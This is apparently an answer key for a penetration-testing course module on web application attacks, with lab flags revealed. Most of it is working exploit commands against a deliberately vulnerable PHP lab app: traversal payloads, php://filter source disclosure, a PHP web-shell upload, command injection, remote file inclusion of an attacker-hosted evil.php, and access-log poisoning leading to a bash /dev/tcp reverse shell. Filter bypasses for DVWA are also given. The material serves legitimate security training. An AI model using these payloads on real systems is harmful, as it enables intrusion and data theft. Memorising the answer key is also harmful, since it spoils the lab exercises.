# Answers: Common Web Application Attacks — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 06 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Exact version digits and byte sizes
depend on the day you built the images, so match the **shape** of the output, not the exact numbers.
CLI commands run inside the attacker after `docker exec -it pen200-m06-kali bash`; proxy steps run on
your host against the loopback URLs. The six flags are fixed lab constants, revealed here — try each
exercise before reading on. A convenience script, [`solve.sh`](solve.sh), runs the non-interactive
flag-grabbing steps end to end from inside the Kali container.

**Flag summary (for self-checking):**

| Class | Flag | Sink / where |
|-------|------|--------------|
| Directory traversal (Ex. 1) | `FLAG-TRAVERSAL-a1b2c3d4` | `readfile` in `download.php`; `/opt/secrets/traversal.flag` |
| Local File Inclusion (Ex. 2) | `FLAG-LFI-5f6e7d8c` | `include` in `include.php`; `config.php` source via `php://filter` |
| File upload (Ex. 3) | `FLAG-UPLOAD-3c4d5e6f` | web shell in `/uploads/`; `/opt/secrets/upload.flag` |
| Command injection (Ex. 4) | `FLAG-CMDI-2b3c4d5e` | `shell_exec` in `ping.php`; `/opt/secrets/cmdi.flag` |
| Remote File Inclusion (Ex. 5) | `FLAG-RFI-9a8b7c6d` | `include` of a remote URL; `/opt/secrets/rfi.flag` |
| LFI → RCE (Ex. 6) | (no new flag — proves RCE) | access-log poisoning + reverse shell |

---

## Exercise 1 — Directory traversal

First see the intended behaviour, then probe for an escape. The endpoint joins `/var/www/html/files/`
with your `file` value and `readfile()`s it:

```bash
curl -s 'http://pen200-m06-webapp/download.php?file=notes.txt'          # intended
curl -s 'http://pen200-m06-webapp/download.php?file=../../../../etc/passwd'
```

```
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

**Depth.** The base is four directories deep (`files` → `html` → `www` → `var` → `/`), so four `../`
reach the root; extra ones are harmless, so `../../../../../../etc/passwd` works too. Now read the
protected flag, which lives outside the web root and is never served normally:

```bash
curl -s 'http://pen200-m06-webapp/download.php?file=../../../../opt/secrets/traversal.flag'
# -> FLAG-TRAVERSAL-a1b2c3d4
```

**Encoded variant** (if a filter stripped literal `../`): URL-encode as `%2e%2e%2f`, double-encode as
`%252e%252e%252f`, or use `....//` (collapses to `../` after a single non-recursive strip):

```bash
curl -s 'http://pen200-m06-webapp/download.php?file=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd'
```

**Reasoning / dead ends.** This is a **read** primitive — `readfile()` never executes PHP, so you can
grab source and secrets but not run code here. An absolute path (`?file=/etc/passwd`) fails on *this*
target because the app prepends the base; it would succeed on an app that does not — always try it.

---

## Exercise 2 — LFI and source disclosure

The viewer uses `include()`, so it *executes* PHP. Confirm inclusion by disclosing a non-PHP file:

```bash
curl -s 'http://pen200-m06-webapp/include.php?file=/etc/passwd'      # LFI confirmed
```

Reading `config.php` directly would run it and print nothing (it only defines variables). Use the
**base64 filter** to get its source instead:

```bash
curl -s 'http://pen200-m06-webapp/include.php?file=php://filter/convert.base64-encode/resource=config.php' \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
```

```php
<?php
$config = [
    'app_name'     => 'Acme Support Portal',
    'build'        => '2.3.1',
    'support_api_key' => 'FLAG-LFI-5f6e7d8c',
];
```

Flag: `FLAG-LFI-5f6e7d8c`.

**Why `include()` beats the Exercise 1 read.** `readfile()` only discloses bytes; `include()` *runs*
any PHP it loads, which is why the same traversal idea becomes code execution in Exercises 5 and 6.
The `resource=config.php` path is relative to `include.php` (both in `/var/www/html`); use
`resource=/var/www/html/config.php` if a relative path misbehaves.

**Dead end worth knowing.** If the loader had appended `.php`, `?file=/etc/passwd` would 404 silently;
you would switch to a wrapper (which here needs no suffix) or a file you control. Do **not** rely on
the `%00` null-byte truncation — patched since PHP 5.3.4.

---

## Exercise 3 — File upload web shell

The uploader trusts the browser-reported `Content-Type` (`$_FILES['avatar']['type']`), which you
control. First prove the directory executes PHP with a harmless probe, then drop a real shell:

```bash
# proof of execution
echo '<?php echo 7*7; ?>' > probe.php
curl -s -F 'avatar=@probe.php;type=image/jpeg' 'http://pen200-m06-webapp/upload.php'
curl -s 'http://pen200-m06-webapp/uploads/probe.php'        # -> 49  (PHP ran)

# the web shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -s -F 'avatar=@shell.php;type=image/jpeg' 'http://pen200-m06-webapp/upload.php'
# -> Saved avatar to /uploads/shell.php
```

Execute commands through it and read the flag:

```bash
curl -s 'http://pen200-m06-webapp/uploads/shell.php?cmd=id'
# uid=33(www-data) gid=33(www-data) ...
curl -s --get --data-urlencode 'cmd=cat /opt/secrets/upload.flag' \
     'http://pen200-m06-webapp/uploads/shell.php'
# -> FLAG-UPLOAD-3c4d5e6f
```

**The check you defeated:** server-side **Content-Type** validation. The body is PHP; the `;type=` in
curl's `-F` sets the multipart part's `Content-Type` to `image/jpeg`, which is all the app inspects.
In Burp you would intercept the upload and edit the `Content-Type` line the same way.

**Dead ends.** If instead an **extension blacklist** were used, try `shell.phtml` / `shell.php5` /
`shell.pHp`; if **content sniffing** were used, prepend `GIF89a;` to the PHP. If `/uploads/` did not
run PHP, the shell would download as text (the `7*7` probe would show the literal source, not `49`) —
then you would chain an LFI to execute it instead.

---

## Exercise 4 — Command injection

`ping.php` concatenates `host` into a shell command, so break out with a separator:

```bash
curl -s 'http://pen200-m06-webapp/ping.php?host=127.0.0.1;id'
```

```
Pinging 127.0.0.1;id ...
PING 127.0.0.1 ... 1 packets transmitted, 1 received ...
uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm)
```

Read the flag (URL-encode the payload so the spaces and `;` survive the query string):

```bash
curl -s --get --data-urlencode 'host=127.0.0.1; cat /opt/secrets/cmdi.flag' \
     'http://pen200-m06-webapp/ping.php'
# -> FLAG-CMDI-2b3c4d5e
```

**Metacharacter used:** `;` (run the next command unconditionally); `|`, `&&`, `` `...` `` and `$(...)`
work too. **Blind confirmation** (if output were not reflected): a time delay proves execution —

```bash
curl -s -o /dev/null -w '%{time_total}\n' 'http://pen200-m06-webapp/ping.php?host=127.0.0.1;sleep+5'
# ~5s => the injected command ran
```

or an out-of-band callback (`; nslookup $(whoami).<your-listener>`).

---

## Exercise 5 — Remote File Inclusion

RFI works here because `php-lab.ini` sets `allow_url_include = On` (secure default: **Off**). Host the
payload on Kali — a machine you own, inside the lab network — and have the viewer include it:

```bash
# on pen200-m06-kali
echo '<?php system($_GET["c"]); ?>' > /tmp/evil.php
(cd /tmp && python3 -m http.server 8000) &

# trigger the remote include and run a command
curl -s --get \
  --data-urlencode 'file=http://pen200-m06-kali:8000/evil.php' \
  --data-urlencode 'c=cat /opt/secrets/rfi.flag' \
  'http://pen200-m06-webapp/include.php'
# -> FLAG-RFI-9a8b7c6d
```

The target fetched `evil.php` over HTTP and `include()` executed it. **Precondition:**
`allow_url_include` must be On (you can confirm it in the `config`/`phpinfo` or simply from the fact
that the remote include executed). On a real modern target this is usually Off, so you would fall back
to LFI → RCE (Exercise 6). **Only** ever host the payload on a box you control — never anything outside
this lab.

---

## Exercise 6 — Capstone: LFI → reverse shell, then DVWA

**Log poisoning → RCE (no RFI, no upload).** Apache logs the `User-Agent`; `www-data` is in the `adm`
group so it can read the log; the viewer `include()`s it as PHP:

```bash
# 1) poison: write PHP into the access log via the User-Agent
curl -s 'http://pen200-m06-webapp/' -A '<?php system($_GET["c"]); ?>'
# 2) include the log and run a command
curl -s 'http://pen200-m06-webapp/include.php?file=/var/log/apache2/access.log&c=id'
# ... (log lines) ... uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm)
```

**Upgrade to an interactive reverse shell:**

```bash
# terminal A (Kali): listen
nc -lvnp 4444

# terminal B (Kali): fire the payload through the poisoned-log include
curl -s --get \
  --data-urlencode 'file=/var/log/apache2/access.log' \
  --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/pen200-m06-kali/4444 0>&1'" \
  'http://pen200-m06-webapp/include.php'
```

Terminal A catches the shell:

```
connect to [...] from (UNKNOWN) [...] 
www-data@support:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm)
www-data@support:/var/www/html$ hostname
support
```

That is a foothold as the web-server user — the input to Linux privilege escalation (Module 14).

**Transfer to DVWA at Medium.** Log in (`admin`/`password`), set **Security → Medium**. Example on the
**Command Injection** page: at Low, `127.0.0.1;id` works; Medium blacklists `;` and `&&`, so pipe
instead:

```
127.0.0.1|id          # '|' is not on Medium's blacklist -> command runs
```

(Equivalently, DVWA's **File Inclusion** at Medium strips `http://` and `../` once, bypassed with
`hTTp://` or `....//`; **File Upload** at Medium checks the MIME type, bypassed exactly as in Exercise
3.) The point: the vulnerability class is unchanged — Medium only adds one filter to step around.

**Dead ends.** If the reverse shell does not connect: confirm the listener name resolves (`nc` on the
`kali` container, reached by `pen200-m06-kali`), that you used `bash -c` (plain `sh` lacks `/dev/tcp`),
and that the payload was URL-encoded. If log inclusion returns the log but no command output, the
poisoning line may have been overwritten far down the file — re-poison and retry immediately.

---

## Self-check quiz

1. **What is the one root cause shared by traversal, LFI/RFI, upload and command injection?**
   Untrusted input reaching a dangerous sink (`readfile`/`include`/`move_uploaded_file`/`system`)
   without adequate validation.

2. **Why can directory traversal read `/etc/passwd` but never give you code execution on its own?**
   Its sink (`readfile`/`fopen`) only *reads bytes*; it does not interpret them. Execution needs a sink
   that runs code (`include`, an executed upload, or a shell call).

3. **Why use `php://filter/convert.base64-encode/resource=config.php` instead of just including
   `config.php`?** `include()` would *execute* the PHP and emit only its output (here, nothing). The
   filter returns the file's **source** (base64-encoded), exposing hard-coded secrets.

4. **What single PHP setting separates exploitable RFI from LFI-only, and what is its secure default?**
   `allow_url_include`. Secure default: **Off** (since PHP 5.2), which permits LFI at most but not
   remote URL inclusion.

5. **An upload form rejects your `.php` file. Name two distinct bypasses for a server-side check.**
   (a) If it checks the **Content-Type**, set it to `image/jpeg` while the body is PHP. (b) If it uses
   an **extension blacklist**, use an alias it missed (`.phtml`, `.php5`, `.pHp`). (c) If it **sniffs
   content**, prepend an image magic string (`GIF89a;`).

6. **The ping tool returns no command output when you append `;id`. How do you confirm injection, and
   what does it tell you?** Use a **blind** check: `;sleep 5` (a ~5s delay proves execution) or an
   out-of-band DNS/HTTP callback. It confirms the sink runs your command even though the result is not
   reflected.

7. **Explain how log poisoning turns an LFI into RCE.** Write attacker-controlled PHP into a file the
   server will later `include()` — e.g. put `<?php system(...) ?>` in the `User-Agent`, which lands in
   the access log; then include the log, and `include()` executes the PHP.

8. **Why does `bash -c 'bash -i >& /dev/tcp/HOST/PORT 0>&1'` need `bash`, not `sh`?** `/dev/tcp` is a
   bash built-in pseudo-device; Debian's `/bin/sh` (dash) does not implement it, so the redirection
   fails under `sh`.

9. **Name the fix that removes the root cause for command injection (not a WAF).** Do not invoke a
   shell with concatenated input: use an **argument-array** API (`exec`/`subprocess.run([...],
   shell=False)`/`ProcessBuilder`) so the input is a single argument never parsed by `/bin/sh`.

10. **For file inclusion, which is the stronger control — an extension/path blacklist or an
    allowlist — and why?** An **allowlist** (map requests to a fixed set of known templates/IDs):
    blacklists are routinely bypassed by aliases, encodings and wrappers, whereas an allowlist admits
    only values you already trust.
